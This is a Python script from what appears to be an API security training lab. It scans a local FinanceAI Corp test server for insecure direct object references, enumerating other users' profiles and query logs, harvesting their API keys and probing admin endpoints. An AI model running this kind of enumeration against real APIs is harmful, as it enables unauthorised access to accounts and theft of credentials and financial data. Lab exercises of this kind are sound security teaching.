# idor_scanner.py
# Insecure Direct Object Reference (IDOR) Scanner
# Enumerates user profiles and query logs via broken access control
# FinanceAI Corp — Day 03 Lab D — API Security Lab
# MITRE ATLAS: AML.T0045 | OWASP API3: Broken Object Level Auth

import httpx

API_BASE = "http://localhost:8000"

# ── Known resource ID patterns to enumerate ───────────────────────────────────
USER_ID_PATTERNS = [
    "user_001", "user_002", "user_003", "user_004", "user_005",
    "user_100", "admin", "admin_001", "superuser",
]

LOG_ID_PATTERNS = [
    "log_001", "log_002", "log_003", "log_004", "log_005",
    "log_006", "log_007", "log_008", "log_009", "log_010",
]


def get_token(api_key: str) -> str | None:
    """Authenticate and retrieve a JWT token."""
    try:
        r = httpx.post(
            f"{API_BASE}/auth/login",
            json={"api_key": api_key},
            timeout=10.0,
        )
        if r.status_code == 200:
            return r.json().get("access_token")
        return None
    except Exception as e:
        print(f"  [AUTH ERROR] {e}")
        return None


def scan_user_idor(token: str, attacking_user: str) -> list:
    """
    Enumerate /users/{user_id} with different user IDs.
    Demonstrates that any authenticated user can read any user's profile
    including their API key — a critical IDOR vulnerability.
    """
    print(f"\n  [IDOR SCAN] Enumerating /users/{{user_id}} as '{attacking_user}'")
    print(f"  {'─' * 55}")

    found = []
    headers = {"Authorization": f"Bearer {token}"}

    for user_id in USER_ID_PATTERNS:
        try:
            r = httpx.get(f"{API_BASE}/users/{user_id}", headers=headers, timeout=8.0)
            if r.status_code == 200:
                data = r.json()
                api_key   = data.get("api_key", "N/A")
                username  = data.get("username", "N/A")
                role      = data.get("role", "N/A")
                tier      = data.get("tier", "N/A")
                is_own    = user_id == attacking_user
                label     = "  (own)" if is_own else "  ← IDOR!"
                print(f"  ✓ {user_id:<12} | {username:<8} | {role:<10} | {tier:<12} | "
                      f"API key: {api_key}{label}")
                found.append({
                    "user_id":   user_id,
                    "username":  username,
                    "role":      role,
                    "tier":      tier,
                    "api_key":   api_key,
                    "is_own":    is_own,
                    "idor":      not is_own,
                })
            elif r.status_code == 404:
                pass  # User not found — expected for non-existent IDs
            elif r.status_code == 403:
                print(f"  ✗ {user_id:<12} | 403 Forbidden (properly protected)")
        except Exception as e:
            print(f"  ! {user_id:<12} | Error: {e}")

    print(f"\n  Found {len(found)} accessible user profiles.")
    idor_count = sum(1 for r in found if r["idor"])
    if idor_count:
        print(f"  ⚠ IDOR confirmed: {idor_count} profiles accessed without authorisation")
        print(f"  ⚠ API keys leaked: {[r['api_key'] for r in found if r['idor']]}")
    return found


def scan_log_idor(token: str, own_user_id: str) -> list:
    """
    Enumerate /logs/{log_id} with different log IDs.
    Demonstrates any authenticated user can read any query log,
    including logs belonging to other users (financial query content).
    """
    print(f"\n  [IDOR SCAN] Enumerating /logs/{{log_id}} as '{own_user_id}'")
    print(f"  {'─' * 55}")

    found = []
    headers = {"Authorization": f"Bearer {token}"}

    for log_id in LOG_ID_PATTERNS:
        try:
            r = httpx.get(f"{API_BASE}/logs/{log_id}", headers=headers, timeout=8.0)
            if r.status_code == 200:
                data    = r.json()
                owner   = data.get("user_id", "N/A")
                query   = data.get("query", "N/A")[:50]
                cost    = data.get("cost", 0)
                is_own  = owner == own_user_id
                label   = "  (own)" if is_own else "  ← IDOR!"
                print(f"  ✓ {log_id} | owner={owner:<10} | cost=${cost:.3f} | "
                      f"'{query}...'{label}")
                found.append({
                    "log_id":  log_id,
                    "owner":   owner,
                    "query":   query,
                    "cost":    cost,
                    "is_own":  is_own,
                    "idor":    not is_own,
                })
            elif r.status_code == 404:
                pass
            elif r.status_code == 403:
                print(f"  ✗ {log_id} | 403 Forbidden (properly protected)")
        except Exception as e:
            print(f"  ! {log_id} | Error: {e}")

    print(f"\n  Found {len(found)} accessible log entries.")
    idor_count = sum(1 for r in found if r["idor"])
    if idor_count:
        print(f"  ⚠ IDOR confirmed: {idor_count} logs accessed without authorisation")
    return found


def scan_admin_endpoints(token: str) -> dict:
    """
    Test access to admin endpoints without admin role.
    """
    print(f"\n  [PRIVILEGE CHECK] Testing admin endpoint access")
    print(f"  {'─' * 55}")

    results = {}
    headers = {"Authorization": f"Bearer {token}"}

    for endpoint in ["/admin/users", "/admin/logs"]:
        try:
            r = httpx.get(f"{API_BASE}{endpoint}", headers=headers, timeout=8.0)
            if r.status_code == 200:
                print(f"  ✓ {endpoint} → 200 OK  ← UNAUTHORISED ACCESS!")
                results[endpoint] = {"status": 200, "accessible": True}
            elif r.status_code == 403:
                print(f"  ✗ {endpoint} → 403 Forbidden  (properly protected)")
                results[endpoint] = {"status": 403, "accessible": False}
            else:
                print(f"  ? {endpoint} → {r.status_code}")
                results[endpoint] = {"status": r.status_code, "accessible": False}
        except Exception as e:
            print(f"  ! {endpoint} → Error: {e}")
            results[endpoint] = {"error": str(e)}

    return results


def run_idor_scan(api_key: str = "ak-basic-alice-001"):
    """
    Run full IDOR scan as a low-privileged user (analyst/basic tier).
    Default: authenticate as Alice (user_001 — analyst, basic tier).
    """
    print("\n" + "=" * 65)
    print("  IDOR SCANNER — FinanceAI Corp AI API")
    print("  OWASP API3: Broken Object Level Authorisation")
    print("  MITRE ATLAS: AML.T0045")
    print("=" * 65)

    # Authenticate
    print(f"\n  Authenticating with API key: {api_key}")
    token = get_token(api_key)
    if not token:
        print("  [ERROR] Could not authenticate. Is the server running?")
        print(f"  Make sure:  uvicorn api_server:app --host 0.0.0.0 --port 8000")
        return

    # Decode token to find own user_id
    from jwt_forge_tool import decode_jwt_payload
    decoded     = decode_jwt_payload(token)
    own_user_id = decoded["payload"].get("sub", "unknown")
    print(f"  Authenticated as: {own_user_id} ({decoded['payload'].get('username')})")
    print(f"  Role: {decoded['payload'].get('role')} | Tier: {decoded['payload'].get('tier')}")

    # Run scans
    user_results = scan_user_idor(token, own_user_id)
    log_results  = scan_log_idor(token, own_user_id)
    admin_results = scan_admin_endpoints(token)

    # Summary
    print("\n" + "=" * 65)
    print("  SCAN SUMMARY")
    print("=" * 65)
    user_idor = sum(1 for r in user_results if r.get("idor"))
    log_idor  = sum(1 for r in log_results  if r.get("idor"))
    admin_exp = sum(1 for v in admin_results.values() if v.get("accessible"))
    print(f"  User profiles accessed (IDOR) : {user_idor}")
    print(f"  Query logs accessed (IDOR)    : {log_idor}")
    print(f"  Admin endpoints exposed       : {admin_exp}")
    print(f"  API keys harvested            : "
          f"{[r['api_key'] for r in user_results if r.get('idor')]}")
    print()
    if user_idor + log_idor + admin_exp > 0:
        print("  ⚠ CRITICAL: Multiple broken access control vulnerabilities confirmed.")
        print("    All findings logged to Splunk index: ai_security")
    print("=" * 65)


if __name__ == "__main__":
    run_idor_scan()
